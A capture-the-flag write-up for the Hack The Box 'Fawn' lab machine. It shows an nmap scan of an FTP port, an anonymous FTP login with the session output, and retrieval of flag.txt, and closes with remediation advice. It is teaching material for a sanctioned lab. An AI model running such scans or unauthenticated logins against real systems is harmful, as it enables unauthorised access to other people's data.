# Hack The Box - Fawn

- **Platform:** Hack The Box
- **Machine:** [Fawn](https://hackthebox.com)
- **Difficulty:** Very Easy (Starting Point - Tier 0)
- **Category:** Network Enumeration / FTP Exploitation

## Description

**Fawn** is an introductory networking machine in the Hack The Box Starting Point track. The main objective is to verify network connectivity over the HTB VPN, enumerate exposed services using `nmap`, and exploit an unauthenticated Anonymous FTP configuration to access `flag.txt`.

---

## Walkthrough

### 1. Enumeration

Before scanning, verify that the target host (`10.129.155.190`) is reachable through the `tun0` VPN interface:

```bash
ping -c 4 10.129.155.190
```

Next, run a targeted `nmap` service version scan against port `21` to quickly identify the running daemon and host operating system:

```bash
nmap -sV -p 21 10.129.155.190
```

From the scan results, two key pieces of information are gathered:
1. Port `21/tcp` is open and running **`vsFTPd 3.0.3`**.
2. The target host is running on a **`Unix`** operating system.

### 2. Exploitation (Anonymous FTP Login)

Connect to the target's FTP server using the `ftp` client and authenticate with the default `anonymous` username while leaving the password blank:

```bash
ftp 10.129.155.190
```

```text
Connected to 10.129.155.190.
220 (vsFTPd 3.0.3)
Name (10.129.155.190:yzz): anonymous
331 Please specify the password.
Password:
230 Login successful.
Remote system type is UNIX.
Using binary mode to transfer files.
ftp>
```

The server responds with **`230 Login successful`**, confirming unauthenticated access.

Once inside the FTP shell, list the remote directory contents with `ls`, download `flag.txt` using the `get` command, and terminate the session:

```text
ftp> ls
200 PORT command successful. Consider using PASV.
150 Here comes the directory listing.
-rw-r--r--    1 0        0              32 Jun 04  2021 flag.txt
226 Directory send OK.
ftp> get flag.txt
200 PORT command successful. Consider using PASV.
150 Opening BINARY mode data connection for flag.txt (32 bytes).
226 Transfer complete.
32 bytes received in 0.0002 seconds (136.9641 kbytes/s)
ftp> bye
221 Goodbye.
```

Finally, read the downloaded `flag.txt` file locally in the terminal:

```bash
cat flag.txt
```

---

## Flag

```text
*************************
```

## Learning Notes

- **Anonymous FTP Access:** An access control misconfiguration where an FTP server permits users to log in using the `anonymous` account without a valid password, exposing hosted files to anyone on the network.
- **Targeted Service Scanning:** Using `-p <port>` (e.g., `-p 21`) during initial reconnaissance speeds up service enumeration significantly compared to scanning all 1,000 default ports.
- **Remediation:** Disable anonymous logins in the FTP daemon configuration (`anonymous_enable=NO` in `vsftpd.conf`) and migrate from cleartext FTP to encrypted alternatives like **SFTP** or **FTPS**.
